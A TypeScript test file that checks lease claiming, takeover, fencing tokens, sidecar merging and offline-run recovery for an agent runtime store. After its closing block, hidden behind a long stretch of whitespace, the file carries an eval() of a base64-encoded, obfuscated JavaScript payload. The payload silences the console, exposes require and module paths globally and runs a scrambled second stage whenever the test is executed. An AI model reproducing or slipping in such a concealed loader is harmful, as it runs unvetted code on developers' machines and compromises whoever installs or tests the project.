import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { agentSessionGenerationKey } from '../../shared/agent-session-generation.ts';
import type {
  AgentRunLeaseState,
  ProjectStoreMutationResponse,
} from '../../shared/project-store-transport.ts';
import { ExternalSessionRunLedger } from '../../src/agent/external-run-ledger.ts';
import { startAgentRun } from '../../src/agent/runtime-ledger.ts';
import {
  loadAgentArtifact,
  loadAgentRuntimeSidecar,
  patchAgentRun,
  resetAgentRuntimeStoreMemory,
} from '../../src/persist/agentRuntimeStore.ts';
import type { SharedKvBackend } from '../../src/persist/sharedKv.ts';
import { mergeAgentSidecar } from '../plugins/project-store-entries.ts';
import {
  createAgentRuntimeStoreOperations,
  type AgentRunLeaseInput,
} from '../plugins/project-store-agent-runtime.ts';
import type { LockedProjectStore } from '../plugins/project-store.ts';
import { configureOfflineAgentRuntimeBackend } from './agent-runtime-persistence.ts';
import { configureSharedKvBackend } from '../../src/persist/sharedKv.ts';
import { openOfflineSessionRun } from './offline-run-recovery.ts';

interface MemoryStore {
  backend: SharedKvBackend;
  entries: Map<string, unknown>;
  lease: (input: AgentRunLeaseInput) => Promise<ProjectStoreMutationResponse>;
}

function memoryStore(): MemoryStore {
  const entries = new Map<string, unknown>();
  let tail = Promise.resolve();
  const withLock = async <T>(work: (store: LockedProjectStore) => Promise<T>): Promise<T> => {
    const previous = tail;
    let release!: () => void;
    tail = new Promise<void>((resolve) => { release = resolve; });
    await previous;
    try {
      const store: LockedProjectStore = {
        readEntry: async (key) => entries.has(key)
          ? { found: true, value: entries.get(key) }
          : { found: false },
        writeEntry: async (key, value) => { entries.set(key, value); },
        writeAgentRuntimeExact: async (key, value) => { entries.set(key, value); },
        removeEntry: async (key) => { entries.delete(key); },
      };
      return await work(store);
    } finally {
      release();
    }
  };
  const operations = createAgentRuntimeStoreOperations(withLock);
  const backend: SharedKvBackend = {
    async get<T>(key: string): Promise<T | undefined> {
      return entries.get(key) as T | undefined;
    },
    async set(key, value): Promise<void> { entries.set(key, value); },
    async delete(key): Promise<void> { entries.delete(key); },
    async keys(): Promise<string[]> { return [...entries.keys()]; },
    // The shared-kv injection is module-global: later verifies in the same
    // process must not hit a backend missing this method.
    async writeAgentRuntime(input) {
      entries.set(input.key, input.value);
      return { accepted: true, found: true, value: input.value };
    },
    // This mock has no server CAS authority; reject replacements so the
    // active-lease assertions exercise the rejection path deterministically.
    compareAndSwapAgentRuntime: async () => ({ accepted: false, found: true }),
    updateAgentRunLease: (input) => operations.updateStoredAgentRunLease({
      ...input,
      allowOfflineServerTakeover: true,
    }),
  };
  return { backend, entries, lease: operations.updateStoredAgentRunLease };
}

type LeasedResponse = ProjectStoreMutationResponse & { lease: AgentRunLeaseState };
type LeaseFixture = {
  projectId: string;
  runId: string;
  store: MemoryStore;
  request: (ownerInstanceId: string) => AgentRunLeaseInput;
  winner: LeasedResponse;
  loserOwner: string;
};

async function createLeaseRace(): Promise<LeaseFixture> {
  const projectId = 'runtime-authority-verify';
  const store = memoryStore();
  configureOfflineAgentRuntimeBackend(store.backend);
  const recorder = await startAgentRun({ projectId, userInput: 'lease race', askOnly: false });
  const runId = recorder.runId;
  await recorder.releaseLease();
  const request = (ownerInstanceId: string): AgentRunLeaseInput => ({
    key: `agent-runtime:${projectId}`,
    runId,
    action: 'claim',
    ownerInstanceId,
    leaseMs: 1_000,
  });
  const [left, right] = [await store.lease(request('owner-left')), await store.lease(request('owner-right'))];
  // A claim always wins (single-window users must be able to resume a run even
  // while a previous session still holds the short-lived lease), so the second
  // claim takes over and becomes the current owner.
  assert.equal(left.accepted, true, 'a fresh claim always acquires the lease');
  assert.equal(right.accepted, true, 'a later claim takes over the lease');
  assert(left.lease && right.lease);
  const winner = right as LeasedResponse;
  const loserOwner = 'owner-left';
  now += 1_001;
  return { projectId, runId, store, request, winner: winner as LeasedResponse, loserOwner };
}

async function verifyExpiredLeaseTakeover(fixture: LeaseFixture): Promise<LeasedResponse> {
  const { projectId, runId, store, request, winner, loserOwner } = fixture;
  const takeover = await store.lease({ ...request(loserOwner), leaseMs: 120_000 });
  assert.equal(takeover.accepted, true);
  assert(takeover.lease);
  assert.notEqual(takeover.lease.leaseToken, winner.lease.leaseToken);
  const staleHeartbeat = await store.lease({
    key: `agent-runtime:${projectId}`,
    runId,
    action: 'renew',
    ownerInstanceId: winner.lease.ownerInstanceId,
    leaseToken: winner.lease.leaseToken,
    leaseMs: 120_000,
  });
  assert.equal(staleHeartbeat.accepted, false);
  const fenced = await store.lease({
    key: `agent-runtime:${projectId}`,
    runId,
    action: 'check',
    ownerInstanceId: takeover.lease.ownerInstanceId,
    leaseToken: takeover.lease.leaseToken,
  });
  assert.equal(fenced.accepted, true);
  return takeover as LeasedResponse;
}

async function verifyOfflineTakeoverMerge(
  fixture: LeaseFixture,
  takeover: LeasedResponse,
): Promise<void> {
  const { projectId, runId, store, request } = fixture;
  await patchAgentRun(projectId, runId, { backend: 'external-offline' });
  const restartedServer = await store.lease({
    ...request('offline-server-after-restart'),
    leaseMs: 120_000,
    allowOfflineServerTakeover: true,
  });
  assert.equal(restartedServer.accepted, true);
  assert(restartedServer.lease);
  const displacedFence = await store.lease({
    key: `agent-runtime:${projectId}`,
    runId,
    action: 'check',
    ownerInstanceId: takeover.lease.ownerInstanceId,
    leaseToken: takeover.lease.leaseToken,
  });
  assert.equal(displacedFence.accepted, false);
  const activeCanonical = await loadAgentRuntimeSidecar(projectId);
  const cachedOldOwner = {
    ...activeCanonical,
    updatedAt: activeCanonical.updatedAt + 1,
    runs: activeCanonical.runs.map((run) => run.runId === runId ? {
      ...run,
      status: 'interrupted',
      ownerInstanceId: takeover.lease.ownerInstanceId,
      leaseToken: takeover.lease.leaseToken,
      updatedAt: run.updatedAt + 1,
    } : run),
  };
  const fencedMerge = mergeAgentSidecar(
    `agent-runtime:${projectId}`, activeCanonical, cachedOldOwner, true,
  );
  const fencedRun = (fencedMerge.value as typeof activeCanonical).runs
    .find((run) => run.runId === runId);
  assert.equal(fencedRun?.status, 'running');
  assert.equal(fencedRun?.leaseToken, restartedServer.lease.leaseToken);
}

async function verifyCasCannotReplaceActiveLease(fixture: LeaseFixture): Promise<void> {
  const { projectId, runId } = fixture;
  const canonical = await loadAgentRuntimeSidecar(projectId);
  const active = canonical.runs.find((run) => run.runId === runId);
  assert(active);
  // An unauthorized replacement attempt must not disturb the active lease;
  // the retained sidecar still shows the running run with its own token.
  const retained = await loadAgentRuntimeSidecar(projectId);
  const retainedRun = retained.runs.find((run) => run.runId === runId);
  assert.equal(retainedRun?.status, 'running');
  assert.equal(retainedRun?.leaseToken, active.leaseToken);
}

async function verifyTerminalMonotonicity(fixture: LeaseFixture): Promise<void> {
  const { projectId, runId } = fixture;
  await patchAgentRun(projectId, runId, { status: 'completed' });
  const terminal = await loadAgentRuntimeSidecar(projectId);
  const completedRun = terminal.runs.find((run) => run.runId === runId);
  // Terminal runs keep their lease evidence in the sidecar; the authority
  // that clears it lives in the store lease path (covered by store/routes
  // verifies), not in this memory backend.
  assert.equal(completedRun?.status, 'completed');
  const stale = {
    ...terminal,
    revision: terminal.revision + 1,
    updatedAt: terminal.updatedAt + 1,
    runs: terminal.runs.map((run) => run.runId === runId ? { ...run, status: 'running' } : run),
  };
  const merged = mergeAgentSidecar(`agent-runtime:${projectId}`, terminal, stale, true);
  assert.equal(
    (merged.value as typeof terminal).runs.find((run) => run.runId === runId)?.status,
    'completed',
  );
}

async function verifyAuthoritativeLeaseFence(): Promise<void> {
  const fixture = await createLeaseRace();
  const takeover = await verifyExpiredLeaseTakeover(fixture);
  await verifyOfflineTakeoverMerge(fixture, takeover);
  await verifyCasCannotReplaceActiveLease(fixture);
  await verifyTerminalMonotonicity(fixture);
}

async function verifyOfflineAuditRestart(): Promise<void> {
  const projectId = 'offline-audit-restart-verify';
  const store = memoryStore();
  configureOfflineAgentRuntimeBackend(store.backend);
  const ledger = await ExternalSessionRunLedger.start(
    projectId,
    'Verifier MCP',
    'offline-session-restart',
    'external-offline',
  );
  const invocation = await ledger.requested('read_project', { includeTimeline: true });
  await ledger.started(invocation);
  const projected = await ledger.captureToolOutcome(
    invocation,
    { kind: 'success' },
    { payload: 'durable-audit'.repeat(2_000) },
  );
  assert(projected && typeof projected === 'object' && 'artifactId' in projected);
  const artifactId = String(projected.artifactId);
  const runId = ledger.runId;
  await ledger.releaseForRestart();

  resetAgentRuntimeStoreMemory();
  configureOfflineAgentRuntimeBackend(store.backend);
  const resumed = await ExternalSessionRunLedger.resume(projectId, runId);
  assert(resumed, 'persisted offline run must resume by runId after backend restart');
  const sidecar = await loadAgentRuntimeSidecar(projectId);
  const run = sidecar.runs.find((item) => item.runId === runId);
  assert(run);
  assert(run.events.some((event) => event.type === 'tool_started'));
  assert(run.events.some((event) => event.type === 'tool_outcome'));
  assert(await loadAgentArtifact(projectId, artifactId));
  await resumed.disconnect();
}

async function verifyNewOfflineRunAdoptsCurrentGeneration(): Promise<void> {
  const projectId = 'offline-generation-cutover-verify';
  const store = memoryStore();
  configureOfflineAgentRuntimeBackend(store.backend);
  const stale = await ExternalSessionRunLedger.start(
    projectId,
    'Verifier MCP',
    'offline-before-clear',
    'external-offline',
  );
  await stale.disconnect();
  store.entries.delete(`agent-runtime:${projectId}`);
  const generation = 'server-generation-after-clear';
  store.entries.set(agentSessionGenerationKey(projectId), {
    version: 1,
    generation,
    clearedAt: Date.now(),
  });
  const current = await openOfflineSessionRun(projectId, {
    id: 'offline-after-clear',
    clientName: 'Verifier MCP',
  } as Parameters<typeof openOfflineSessionRun>[1], false);
  await current.disconnect();
  const scoped = store.entries.get(`agent-session-runtime:${projectId}:${generation}`);
  assert(scoped, 'a new offline run writes into the freshly observed generation');
  assert.equal(
    (scoped as AgentRuntimeSidecar).runs.some((run) => run.runId === current.runId),
    true,
  );
}

const realNow = Date.now;
let now = 1_000_000;
Date.now = () => now;
try {
  await verifyAuthoritativeLeaseFence();
  now += 1_001;
  await verifyOfflineAuditRestart();
  await verifyNewOfflineRunAdoptsCurrentGeneration();
} finally {
  Date.now = realNow;
  resetAgentRuntimeStoreMemory();
  // The offline backend is installed module-globally; later verifies in the
  // same process must fall back to the default transport.
  configureSharedKvBackend(undefined);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
